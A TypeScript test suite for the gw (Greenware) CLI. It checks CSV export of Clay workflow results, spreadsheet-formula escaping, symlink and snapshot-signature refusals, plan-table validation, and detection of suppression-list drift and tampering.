  expect(exportResults(t.f, ref)).toMatchObject({ rows: 2, tests: 0, unknown: 0 });
});

test("after a Publish that was cut off, a run from before it was found live isn't left out as a test", () => {
  const cell = { domain: "acme.com" };
  // Live from 1 December. The publish was only recorded on the 10th, so the run of the 8th came before that.
  const found = "2026-12-10T00:00:00.000Z";
  const { ref, dir } = exporting([live("wfr_1"), { runId: "wfr_0", status: "completed", createdAt: "2026-11-30T09:00:00.000Z" }], results(cell), found);
  writeFileSync(join(dir, "published.json"), JSON.stringify({ workflowId: "wf_9", publishedAt: found, recoveredAfterInterruption: true }));
  // The publish call was answered, and gw stopped before it saved the record: its own time counts.
  writeFileSync(ledgerPath(t.f, "acme"), line({ ts: "2026-12-01T00:00:00.000Z", stage: "publish", args: PUBLISH, class: "gated" }));
  expect(exportResults(t.f, ref)).toMatchObject({ rows: 1, tests: 1, unknown: 0 });
  // Cut off before the answer: live at some time between the two.
  writeFileSync(ledgerPath(t.f, "acme"), `${JSON.stringify({ phase: "started", callId: "c1", ts: "2026-12-01T00:00:00.000Z", play: "acme/p1", stage: "publish", mode: "live", args: PUBLISH, class: "gated", pid: 1, host: "gone", deadline: "2026-12-01T00:05:00.000Z" })}\n`);
  expect(() => exportResults(t.f, ref)).toThrow(/for 1 of the 1 completed run since acme\/p1 went live: it isn't recorded when exactly the workflow went live/);
  // No record of it at all: neither run is called a test.
  rmSync(ledgerPath(t.f, "acme"));
  expect(() => exportResults(t.f, ref)).toThrow(/for 2 of the 2 completed runs/);
});

test("gw export is a person's, writes into no linked folder, and keeps its mark and the older file apart", () => {
  const { ref, dir, calls } = exporting([live("wfr_1")], results({ domain: "acme.com", Greenware_Test_Run: "no" }));
  for (const name of ["GW_STAGE", "GW_PLAY", "GW_STAGE_PROOF"]) {
    process.env[name] = "x";
    try {
      expect(() => exportResults(t.f, ref), name).toThrow(/a person runs it, outside a play stage/);
    } finally {
      delete process.env[name];
    }
  }
  const elsewhere = join(t.f.root, "elsewhere");
  mkdirSync(elsewhere);
  symlinkSync(elsewhere, join(dir, "deliverables"));
  expect(() => exportResults(t.f, ref)).toThrow(/deliverables is a link, so the results would land wherever it points/);
  rmSync(join(dir, "deliverables"));
  expect(existsSync(join(t.f.root, "clay-calls.txt")) ? calls() : []).toEqual([]);
  // A result can't bring its own mark, in either file.
  for (const testRuns of [false, true]) expect(() => exportResults(t.f, ref, { testRuns })).toThrow(/has a field named "Greenware_Test_Run", the name of the column that marks test runs\. No CSV was written: rename the field in "\[GREENWARE\] result"\.$/);
  // The file of an earlier export is named, so nobody takes it for this one's.
  const old = join(dir, "deliverables", "results.csv");
  writeFileSync(old, "older");
  utimesSync(old, new Date("2026-12-02T10:30:00.000Z"), new Date("2026-12-02T10:30:00.000Z"));
  expect(() => exportResults(t.f, ref)).toThrow("The older results.csv is still there, from 2026-12-02 10:30 UTC.");
  expect(() => exportResults(t.f, ref, { testRuns: true })).not.toThrow("still there");
  expect(readFileSync(old, "utf8")).toBe("older");
});

test("gw export keeps a file somebody changed under its own date, and replaces only what it wrote itself", () => {
  const { ref, dir } = exporting([live("wfr_1")], `cp "$GW_EXPORT_FILE" "$out"; ${say("finished")}`);
  const clayHas = (domain: string) => writeFileSync(process.env.GW_EXPORT_FILE!, `nd_res\n${row({ domain })}\n`);
  const at = (path: string, time: string) => utimesSync(path, new Date(time), new Date(time));
  const names = () => readdirSync(join(dir, "deliverables")).sort();
  process.env.GW_EXPORT_FILE = join(t.f.root, "clay.csv");
  try {
    for (const [testRuns, name] of [[false, "results"], [true, "results-with-tests"]] as const) {
      const path = join(dir, "deliverables", `${name}.csv`);
      clayHas("first.example");
      expect(exportResults(t.f, ref, { testRuns }).kept).toBeUndefined();
      // As gw wrote it: replaced, with nothing kept.
      clayHas("second.example");
      expect(exportResults(t.f, ref, { testRuns }).kept).toBeUndefined();
      // With a person's notes: kept, byte for byte. A second one of the same minute gets a name of its own.
      for (const [notes, kept] of [["called them\n", `${name}-2026-12-09-1015.csv`], ["called them twice\n", `${name}-2026-12-09-1015-2.csv`]] as const) {
        writeFileSync(path, notes);
        at(path, "2026-12-09T10:15:30.000Z");
        expect(exportResults(t.f, ref, { testRuns }).kept).toBe(join(dir, "deliverables", kept));
        expect(readFileSync(join(dir, "deliverables", kept), "utf8")).toBe(notes);
        expect(readFileSync(path, "utf8")).toContain("second.example");
      }
      // Without gw's own record of what it wrote, a file that would change is kept.
      rmSync(join(t.f.root, ".greenware", "exports"), { recursive: true });
      expect(exportResults(t.f, ref, { testRuns }).kept).toBeUndefined();
      rmSync(join(t.f.root, ".greenware", "exports"), { recursive: true });
      clayHas("third.example");
      at(path, "2026-12-10T08:00:00.000Z");
      expect(exportResults(t.f, ref, { testRuns }).kept).toBe(join(dir, "deliverables", `${name}-2026-12-10-0800.csv`));
    }
    expect(names()).toHaveLength(8);
    writeFileSync(join(dir, "deliverables", "results.csv"), "mine");
    at(join(dir, "deliverables", "results.csv"), "2026-12-11T08:00:00.000Z");
    expect(cliExport()).toContain(`  The older file wasn't as Greenware last wrote it, so it's kept: ${join(dir, "deliverables", "results-2026-12-11-0800.csv")}\n`);
  } finally {
    delete process.env.GW_EXPORT_FILE;
  }
});

test("gw export says where the older file is when it can't note what it wrote, and refuses a folder in the file's place", () => {
  const { ref, dir } = exporting([live("wfr_1")], results({ domain: "acme.com" }));
  const path = join(dir, "deliverables", "results.csv");
  mkdirSync(join(dir, "deliverables"), { recursive: true });
  writeFileSync(path, "mine");
  utimesSync(path, new Date("2026-12-09T10:15:00.000Z"), new Date("2026-12-09T10:15:00.000Z"));
  // A file where the folder of records belongs: nobody can write in there, whoever runs the test.
  writeFileSync(join(t.f.root, ".greenware", "exports"), "");
  const kept = join(dir, "deliverables", "results-2026-12-09-1015.csv");
  const said = cliExport();
  expect(said).toContain(`  The older file wasn't as Greenware last wrote it, so it's kept: ${kept}\n`);
  expect(said).toMatch(/⚠ Greenware couldn't note what it wrote in \.greenware\/exports \(.+\), so the next export will keep this file under its own date too/);
  expect([readFileSync(kept, "utf8"), readFileSync(path, "utf8")]).toEqual(["mine", '"domain"\r\n"acme.com"\r\n']);
  rmSync(path);
  mkdirSync(path);
  expect(() => exportResults(t.f, ref)).toThrow(`${path} is a folder, and the results go into a file with that name. No CSV was written. Export again once no folder has that name.`);
});

test("with a signed snapshot from before it listed steps, Clay says which step holds the results", () => {
  const { ref, dir, calls } = exporting([live("wfr_1")], `${file("nd_res,nd_raw", '"{""domain"":""acme.com""}","{""phone"":""1""}"')}; ${say("finished")}`);
  const files = ["build.json", "snapshot.json"].map((name) => join(dir, name));
  const [build, snapshot] = files.map((path) => readFileSync(path, "utf8")) as [string, string];
  const { mac: _, draftNodes: __, ...older } = JSON.parse(snapshot);
  writeFileSync(files[1]!, JSON.stringify(signRecord(t.f.root, older)));
  const bin = process.env.GW_CLAY_BIN!;
  const clay = readFileSync(bin, "utf8");
  const nodes = (answer: string) => writeFileSync(bin, clay.replace('  "workflows runs")', `  "workflows nodes") ${answer};;\n  "workflows runs")`));
  const node = `case "$5" in nd_res) n="[GREENWARE] result";; *) n="Look up person";; esac; echo "{\\"workspace\\":{\\"id\\":\\"ws_demo\\"},\\"node\\":{\\"id\\":\\"$5\\",\\"nodeType\\":\\"code\\",\\"name\\":\\"$n\\"}}"`;
  nodes(node);
  // build.json calls the step with the phone numbers the result.
  writeFileSync(files[0]!, build.replace("nd_res", "nd_raw"));
  expect(() => exportResults(t.f, ref)).toThrow(/build\.json says the step nd_raw is "\[GREENWARE\] result", .* and Clay says it is "Look up person", .*No CSV was written\. Restore build\.json from git/);
  expect(calls()).toEqual([]);
  writeFileSync(files[0]!, build);
  expect(exportResults(t.f, ref)).toMatchObject({ nodeId: "nd_res", columns: ["domain"] });
  nodes(`echo '{"error":{"code":"not_found","message":"no such node"}}' >&2; exit 6`);
  expect(() => exportResults(t.f, ref)).toThrow(/Clay didn't show that step \(exit 6: .*No CSV was written/);
});

/** What `gw export acme/p1` prints. */
function cliExport(...more: string[]): string {
  const r = Bun.spawnSync([process.execPath, join(PACKAGE_ROOT, "src", "cli", "main.ts"), "export", "acme/p1", ...more], { env: { ...process.env, GW_HOME: t.f.root, GW_CLAY: "live", GW_NO_UPDATE_CHECK: "1", NO_COLOR: "1" } });
  return r.stdout.toString() + r.stderr.toString();
}

test("gw export says when live runs failed or are still going, how many and which, as the file lacks them", () => {
  const failed = ["wfr_f1", "wfr_f2", "wfr_f3", "wfr_f4", "wfr_f5", "wfr_f6"].map((id) => live(id, "failed"));
  const { ref } = exporting([live("wfr_1"), live("wfr_r", "running"), ...failed, { ...live("wfr_t", "failed"), createdAt: "2026-11-30T09:00:00.000Z" }], results({ domain: "=1+1" }));
  const r = exportResults(t.f, ref);
  expect(cliExport()).toContain("  ⚠ The file is partial: it has only completed runs. Not in it: 1 running live run (wfr_r), 6 failed live runs (wfr_f1,");
  expect(cliExport()).toContain("  1 cell that a spreadsheet could read as a formula starts with an apostrophe (')\n");
  expect(r.others).toEqual(["1 running live run (wfr_r)", "6 failed live runs (wfr_f1, wfr_f2, wfr_f3, wfr_f4, wfr_f5, and 1 more)"]);
  // The file with the tests lacks the failed test too.
  expect(exportResults(t.f, ref, { testRuns: true }).others).toEqual(["1 running run (wfr_r)", "7 failed runs (wfr_f1, wfr_f2, wfr_f3, wfr_f4, wfr_f5, and 2 more)"]);
  // Runs that may be tests don't stop an export they aren't part of, and it says so.
  writeFileSync(join(t.f.root, "runs.json"), JSON.stringify({ data: [live("wfr_1"), { ...live("wfr_u", "failed"), createdAt: "2026-12-20T09:00:00.000Z" }], workspace: { id: "ws_demo" } }));
  appendFileSync(ledgerPath(t.f, "acme"), line({ ts: "2026-12-20T09:00:00.000Z", args: TEST_RUN, started: null }));
  expect(exportResults(t.f, ref)).toMatchObject({ rows: 1, unknown: 0, others: ["1 failed run, maybe a test (wfr_u)"] });
  // With none completed there is no file, and the reason is said.
  writeFileSync(join(t.f.root, "runs.json"), JSON.stringify({ data: [live("wfr_f1", "failed")], workspace: { id: "ws_demo" } }));
  expect(() => exportResults(t.f, ref)).toThrow(/has no completed live run yet\. No CSV was written\. It has 1 failed live run \(wfr_f1\)\./);
  expect(() => exportResults(t.f, ref, { status: "done" })).toThrow('--status must be one of pending, running, paused, waiting, completed, failed, cancelled (got "done")');
  // A refusal gives the reasons for the runs of the file only.
  writeFileSync(join(t.f.root, "runs.json"), JSON.stringify({ data: [live("wfr_1"), { ...live("wfr_u", "failed"), createdAt: "2026-12-20T09:00:00.000Z" }, { ...live("wfr_v", "failed"), createdAt: "2026-12-15T09:00:00.000Z" }], workspace: { id: "ws_demo" } }));
  expect(exportResults(t.f, ref).others).toEqual(["2 failed live runs, 1 of them maybe a test (wfr_v, wfr_u)"]);
  appendFileSync(ledgerPath(t.f, "acme"), line({ args: TEST_RUN, started: null }));
  expect(() => exportResults(t.f, ref)).toThrow(/for 1 of the 1 completed run since acme\/p1 went live: the answer to a test started around 2026-12-08 09:00 UTC never named its runs\. No CSV/);
});

test("gw export reads the workflow the engine signed, and refuses when build.json names another one (ORCHID-799)", () => {
  const { ref, dir } = exporting([live("wfr_1")], `${file("nd_res,nd_raw", '"{""domain"":""acme.com""}","{""phone"":""1""}"')}; ${say("finished")}`);
  const files = ["build.json", "snapshot.json"].map((name) => join(dir, name));
  const [build, snapshot] = files.map((path) => readFileSync(path, "utf8")) as [string, string];
  const resigned = (change: object) => {
    const { mac: _, ...record } = JSON.parse(snapshot);
    return JSON.stringify(signRecord(t.f.root, { ...record, ...change }));
  };
  const cases: [string, string | null, RegExp][] = [
    // A late process points build.json at another workflow: both are named, and neither is picked.
    [build.replace("wf_9", "wf_other"), snapshot, /build\.json names the workflow wf_other, and the signed snapshot names wf_9, .*No CSV was written/],
    // The right workflow, and another of its steps called the result.
    [build.replace("nd_res", "nd_raw"), snapshot, /build\.json says the step nd_raw is "\[GREENWARE\] result", and the signed snapshot says it is "Look up person"/],
    [build.replace("nd_res", "nd_gone"), snapshot, /the signed snapshot has no such step/],
    // The snapshot changed to match, without this factory's signature; another play's, signed; none.
    [build.replace("wf_9", "wf_other"), snapshot.replace("wf_9", "wf_other"), /its snapshot\.json isn't as this factory signed it.*so it isn't used\./],
    [build, resigned({ play: "acme/p2" }), /snapshot\.json is acme\/p2's, not its own/],
    [build, null, /has no signed snapshot/],
  ];
  for (const [b, s, error] of cases) {
    writeFileSync(files[0]!, b);
    if (s === null) rmSync(files[1]!);
    else writeFileSync(files[1]!, s);
    for (const testRuns of [false, true]) expect(() => exportResults(t.f, ref, { testRuns })).toThrow(error);
  }
  // Refused before Clay is asked anything.
  expect(existsSync(join(t.f.root, "clay-calls.txt"))).toBe(false);
  expect(existsSync(join(dir, "deliverables", "results.csv"))).toBe(false);
  writeFileSync(files[0]!, build);
  writeFileSync(files[1]!, snapshot);
  expect(exportResults(t.f, ref)).toMatchObject({ workflowId: "wf_9", nodeId: "nd_res", rows: 1, columns: ["domain"] });
});

test("the README of a play that exports its results names the file's columns, as its result step declares them", () => {
  t = tempFactory();
  const dir = playDir(t.f, createPlay(t.f, "acme", "lookalikes", { id: "p1" }));
  mkdirSync(join(dir, "build"), { recursive: true });
  mkdirSync(join(dir, "deliverables"), { recursive: true });
  writeFileSync(join(dir, "build.json"), JSON.stringify({ workflowId: "wf_9", workflowName: "x", triggerIds: ["trg_1"], nodes: [{ id: "nd_res", name: "[GREENWARE] result", nodeType: "code" }] }));
  const errors = (readme: string, outputSchema: object) => {
    writeFileSync(join(dir, "build", "graph.json"), JSON.stringify({ nodes: [{ id: "nd_res", outputSchema }] }));
    writeFileSync(join(dir, "deliverables", "README.md"), readme);
    return validateStage("document", dir, t.f.config).filter((e) => e.includes("results"));
  };
  const flat = { domain: "string", brief: "string" };
  expect(errors("## Runbook\nRun gw export: it has a brief per person.\n", flat)).toEqual([expect.stringContaining("Columns of `deliverables/results.csv`: `domain`, `brief`")]);
  expect(errors("Columns of `deliverables/results.csv`: `domain`.\n", { type: "object", properties: flat })).toEqual([expect.stringContaining("leaves out `brief`")]);
  // A column the plan promised and the step doesn't return: the client would look for it in vain.
  expect(errors("Columns of `deliverables/results.csv`: `domain`, `brief`.\n", { domain: "string" })).toEqual([expect.stringContaining("names `brief`, which the \"[GREENWARE] result\" step doesn't return")]);
  expect(errors("Columns of `deliverables/results.csv`: `domain`, `brief`.\n", flat)).toEqual([]);
});

// ORCHID-252: two real plays stopped at Plan in `manual`. Both first attempts described their data correctly, but
// neither snapshot said `audiencesAvailable: false`, so the Audiences vocabulary was demanded. Rows below are the
// real tables: the factory tiered-TAM attempt 1 (from its events.jsonl), the twin lookalikes attempt 2 (its plan.md),
// and the twin's attempt 1 rebuilt from attempt 2 plus the origin prefixes its errors quoted.
const TIERED_TAM_DATA = [
  "| source | Find leads: US enterprise 5k+ (financial services first) | search: Find leads `cpj_criteria` companies, limit 15 | 15 hits |",
  "| source | Find leads: US mid-market 100–2,000 software | search: same trigger, `dslQuery` swapped, limit 15 | 15 hits |",
  "| source | Fallback if Find leads isn't enabled | csv: Clay Search export, ≤30 rows | ≤30 |",
  "| suppression | customers (22 logos + subsidiary aliases) | list: suppression/customers | ~22 entries + aliases |",
  "| suppression | partners-investors (Wipro + 8 investors) | list: suppression/partners-investors | 9 entries |",
  "| suppression | competitors (13 domains + Microsoft/AWS/Google families) | list: suppression/competitors | ~13 + ~15 aliases |",
  "| suppression | factory (factory.com, factory.ai) | list: suppression/factory | 2 |",
  "| output | [GREENWARE] result | export: deliverables/results.csv | ~30 account rows (~25 included) + ≤3 contact rows per T1 |",
].join("\n");
const TIERED_TAM_RELABELLED = TIERED_TAM_DATA.replace(/\| (search|csv|list|export): /g, "| net-new: ");
const LOOKALIKES_RELABELLED = [
  "| source | Weekly batch payload: closed-won seeds (last 45 days, Stage = Closed Won) | net-new: no verifiable saved cut (R1); delivered as webhook `payload.seeds` (Salesforce Opportunity export: Account Name, domain, CloseDate, Amount, Account.OwnerId) | unknown; capped at 5 seeds/run |",
  "| suppression | Actively owned accounts, Type = Customer, accounts with open opps | net-new: not a saved cut; delivered as webhook `payload.owned_accounts` (Salesforce Account export: domain, LinkedIn company id, reason) | unknown |",
  "| suppression | Partners, competitors, DNC | net-new: not in CRM; static list a person maintains, delivered as webhook `payload.partners_competitors_dnc` | unknown |",
  "| suppression | Previously surfaced candidates | net-new: not in CRM (candidates are net-new accounts); delivered as webhook `payload.surfaced` (cumulative prior `results.csv`: domain, LinkedIn id) | 0 on the first run |",
  "| suppression | AE denials (180-day block) | net-new: not in CRM; delivered as webhook `payload.denials` (domain, LinkedIn id, denied_date) | 0 on the first run |",
  "| output | [GREENWARE] result | net-new: run export, not an Audiences write; `Run export` node → `deliverables/results.csv` | ≤ 30 candidate rows/run |",
].join("\n");
const LOOKALIKES_DATA = LOOKALIKES_RELABELLED.replace(/net-new: [^|]*?delivered as webhook (`payload\.\w+`)/g, "webhook: $1").replace(
  /net-new: run export[^|]*/,
  "export: deliverables/results.csv ",
);

/** A play folder with no workspace.json (never researched), or one listing no saved segment. */
function snapshotFolder(snapshot: object | null) {
  t = tempFactory();
  const dir = join(t.f.root, "play");
  const client = join(dir, ".greenware", "context", "client");
  mkdirSync(client, { recursive: true });
  if (snapshot) writeFileSync(join(client, "workspace.json"), JSON.stringify(wsFacts(snapshot as Record<string, unknown>)));
  return dir;
}

test("ORCHID-252: with no saved segment or no snapshot, a webhook/CSV/search data table passes Plan", () => {
  expect(LOOKALIKES_DATA).toContain("| webhook: `payload.seeds` (Salesforce Opportunity export");
  expect(LOOKALIKES_DATA).toContain("| export: deliverables/results.csv |");
  // The real factory's old snapshot: a free-text plan_upgrade_required note, no audiencesAvailable flag, no segments.
  const oldNote = { audiences: {}, fields: {}, note: "Audiences not readable on this Clay plan (plan_upgrade_required)." };
  for (const snapshot of [null, oldNote, { audiences: { companies: [] }, audiencesAvailable: true }]) {
    expect(plan(snapshotFolder(snapshot), LOOKALIKES_DATA)).toEqual([]);
    const dir = snapshotFolder(snapshot);
    expect(plan(dir, TIERED_TAM_DATA)).toEqual([]);
    expect(planDescribesData(dir)).toBe(true);
  }
  // A workspace with a saved segment keeps the Audiences vocabulary (the existing test above), and the data form is
  // all-or-nothing: one Audiences row in a data table is reported with the alternative spelled out.
  // A table of only `table:` sources is valid on either plan, so it doesn't switch the vocabulary.
  const tablesOnly = snapshotFolder(null);
  plan(tablesOnly, "| source | Accounts | table: t_abc123 | 10 |");
  expect(planDescribesData(tablesOnly)).toBe(false);
  const mixed = plan(snapshotFolder(null), [LOOKALIKES_DATA, "| suppression | lookalike accounts | net-new — why not CRM: Search | 5 |"].join("\n"));
  expect(mixed).toContainEqual(expect.stringContaining("the table may instead describe the play's data, with every row's origin starting csv, webhook"));
});

test("ORCHID-252: the relabelled retries get the exact net-new form, not a keyword guess", () => {
  for (const rows of [LOOKALIKES_RELABELLED, TIERED_TAM_RELABELLED]) {
    const all = plan(snapshotFolder(null), rows);
    // These four-column rows are audiences, so they also lack ORCHID-419's Key and Justification columns.
    expect(all).toContainEqual(expect.stringContaining("needs Key and Justification columns"));
    const errs = all.filter((e) => !e.includes("needs Key and Justification columns"));
    expect(errs.length).toBeGreaterThan(0);
    for (const e of errs) expect(e).toContain('"net-new — why not CRM: <reason>"');
    for (const e of errs) expect(e).toContain("the table may instead describe the play's data");
  }
});

test("ORCHID-252: a data table's suppression may be delivered with the records; anything else still names its forms", () => {
  const dir = playFolder(false);
  const src = "| source | Seeds | webhook: `payload.seeds` | 5 |";
  const out = "| output | [GREENWARE] result | export: deliverables/results.csv | 30 |";
  expect(plan(dir, [src, "| suppression | Denials | webhook: `payload.denials` | 0 |", "| suppression | DNC | csv: dnc.csv | 40 |", out].join("\n"))).toEqual([]);
  expect(plan(dir, [src, "| suppression | Denials | search: x | 0 |", out].join("\n"))[0]).toContain("or delivered with the records (origin webhook or csv)");
});

test("a destination that only mentions a Clay table is not a request for one; writing or creating one still is (ORCHID-604)", () => {
  const dir = playFolder(true);
  for (const prose of [
    "HubSpot: update the company instead of a Clay table",
    "Salesforce task (not a Clay table)",
    "Run export: deliverables/results.csv (a person can import it into their Clay table)",
    "CRM upsert, replacing the old Clay table",
  ]) {
    expect(decompose(dir, [prose])).toEqual([]);
  }
  for (const asked of [
    "Clay table [GREENWARE] accounts",
    "Write rows to a Clay table",
    "Run export: deliverables/results.csv, then append rows to the table",
    "Run export: create a new Clay table for AEs",
    "Not Salesforce: a Clay table of accounts",
    "t_abc123",
  ]) {
    expect(decompose(dir, [asked])[0]).toContain("tables are inventory only");
  }
});

test("a webhook or schedule source row is accepted beside saved segments even when the table stays an audience table (ORCHID-604)", () => {
  const dir = playFolder(true);
  const rows = ["| source | Demo form | webhook: POST | ~40 |", "| suppression | `audseg_real1` | existing | 40 |", "| output | [GREENWARE] routed | new | ~40 |"].join("\n");
  const errors = plan(dir, rows, '{"triggers":[{"name":"demo-form","need":"incoming-webhook","type":"webhook","recordOrigin":"run"}],"fields":[],"audiences":[],"records":[],"external":[]}');
  expect(errors.filter((e) => e.includes("Demo form"))).toEqual([]);
});

test("ORCHID-249: validateStage(build) fails when a planned suppression list node is missing from build.json", () => {
  const dir = playFolder(false, ["customers"]);
  const fx = readFileSync(join(SCRIPTED_DIR, "no-audiences", "plan", "plan.md"), "utf8");
  writeFileSync(join(dir, "plan.md"), fx);
  writeFileSync(join(dir, "build.md"), "# Build\n\n## Built\nx\n\n## Deviations from plan\nNone.\n\n## Open issues\nNone.\n");
  const withSup = [
    { id: "n1", name: "Find similar companies", nodeType: "tool" },
    { id: "n2", name: "[GREENWARE] suppress: customers", nodeType: "code" },
    { id: "n3", name: "[GREENWARE] result", nodeType: "code" },
  ];
  writeFileSync(join(dir, "build.json"), JSON.stringify({ workflowId: "wf_1", workflowName: "x", triggerIds: ["trg_1"], nodes: withSup }));
  expect(validateStage("build", dir, t.f.config)).toEqual([]);
  // Drop the suppression node from build.json -> fails validation.
  writeFileSync(join(dir, "build.json"), JSON.stringify({ workflowId: "wf_1", workflowName: "x", triggerIds: ["trg_1"], nodes: withSup.filter((n) => !n.name.includes("suppress:")) }));
  expect(validateStage("build", dir, t.f.config)).toContainEqual(expect.stringContaining('[GREENWARE] suppress: customers'));
});

test("ORCHID-249: postBuildChecks refuses altered suppression code and Gate A asks about a saved list the plan leaves out", async () => {
  t = tempFactory();
  process.env.GW_SCENARIO = "no-audiences";
  await refreshWorkspace(t.f, "acme");
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\n");
  writeFileSync(join(t.f.root, "open-opps.csv"), "domain\nprospect.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const runner = new ScriptedRunner("no-audiences");
  const ref = createPlay(t.f, "acme", "lookalikes off last 45 days of closed-won", { id: "sup-check" });
  await advance(t.f, ref, { runner });
  acceptAllDefaults(t.f, ref);
  let play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("gate_a");
  // Saved after Plan, so plan.md has no step for it: Gate A asks about it by name.
  saveSuppressionList(t.f, "acme", readSuppressionCsv("open-opps", join(t.f.root, "open-opps.csv")));
  const reviewA = gateReviewLines(t.f, play, "A").map((l) => l.text).join("\n");
  expect(reviewA).toContain("open-opps");
  decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts", withoutLists: ["open-opps"] });
  play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("gate_b");
  // Reject Gate B back to Build, alter the suppression node's code in Clay, and verify postBuildChecks refuses it.
  decideGate(t.f, ref, { gate: "B", decision: "rejected", to: "build", comment: "check suppression code tampering" });
  const buildPlay = loadPlay(t.f, ref);
  const dir = playDir(t.f, ref);
  const built = JSON.parse(readFileSync(join(dir, "build.json"), "utf8")) as { workflowId: string; nodes: Array<{ id: string; name: string }> };
  const simNode = built.nodes.find((n) => n.name === "Closest company")!;
  const supNode = built.nodes.find((n) => n.name === "[GREENWARE] suppress: customers")!;
  const patchFile = join(dir, "tamper-sup.json");
  writeFileSync(patchFile, JSON.stringify({ nodeType: "code", name: "[GREENWARE] suppress: customers", code: "def handler(context):\n    return {'suppressed': False, 'key': ''}\n", incomingEdges: [{ sourceNode: simNode.id }] }));
  const upd = clayx(["workflows", "nodes", "update", built.workflowId, supNode.id, "--input", "tamper-sup.json"], { factory: t.f, client: loadClient(t.f, "acme"), stage: "build", play: buildPlay, mode: "twin" });
  expect(upd.stderr).toBe("");
  expect(upd.exitCode).toBe(0);
  clayx(["workflows", "nodes", "get", built.workflowId, supNode.id], { factory: t.f, client: loadClient(t.f, "acme"), stage: "build", play: buildPlay, mode: "twin" });
  const errs = postBuildChecks(t.f, buildPlay, new Date().toISOString());
  expect(errs).toContainEqual(expect.stringContaining("suppression/customers.py verbatim"));
}, 60_000);

test("ORCHID-248: changing a suppression list after Build flags Gate B, blocks approval, and voids an existing Gate B approval", async () => {
  t = tempFactory();
  process.env.GW_SCENARIO = "no-audiences";
  await refreshWorkspace(t.f, "acme");
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const runner = new ScriptedRunner("no-audiences");
  const ref = createPlay(t.f, "acme", "lookalikes off last 45 days of closed-won", { id: "sup-drift" });
  await advance(t.f, ref, { runner });
  acceptAllDefaults(t.f, ref);
  let play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("gate_a");
  decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
  play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("gate_b");
  // Re-save `customers` with a new domain after Build -> Gate B warns and refuses approval.
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\nnewcustomer.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const reviewB = gateReviewLines(t.f, play, "B").map((l) => l.text).join("\n");
  expect(reviewB).toContain('suppression list "customers" changed after Build');
  expect(reviewB).toContain("gw reject acme/sup-drift --gate B --to build");
  expect(() => decideShown(t.f, ref, { gate: "B", decision: "approved", acceptUnverified: "Twin demo has no holdouts", ackNoStandards: true })).toThrow(/suppression list "customers" changed after Build/);
  // Restore the original list -> Gate B can be approved, and changing the list afterward voids isGateApproved(..., "B").
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  decideShown(t.f, ref, { gate: "B", decision: "approved", acceptUnverified: "Twin demo has no holdouts", ackNoStandards: true });
  expect(isGateApproved(t.f, ref, "B")).toBe(true);
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\nlatecustomer.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  expect(isGateApproved(t.f, ref, "B")).toBe(false);
  // And Publish itself puts nothing live on the old list.
  expect(runPublish(t.f, loadPlay(t.f, ref))).toMatchObject({ ok: false, error: expect.stringContaining("Suppression list changed after Build (customers)") });
}, 60_000);
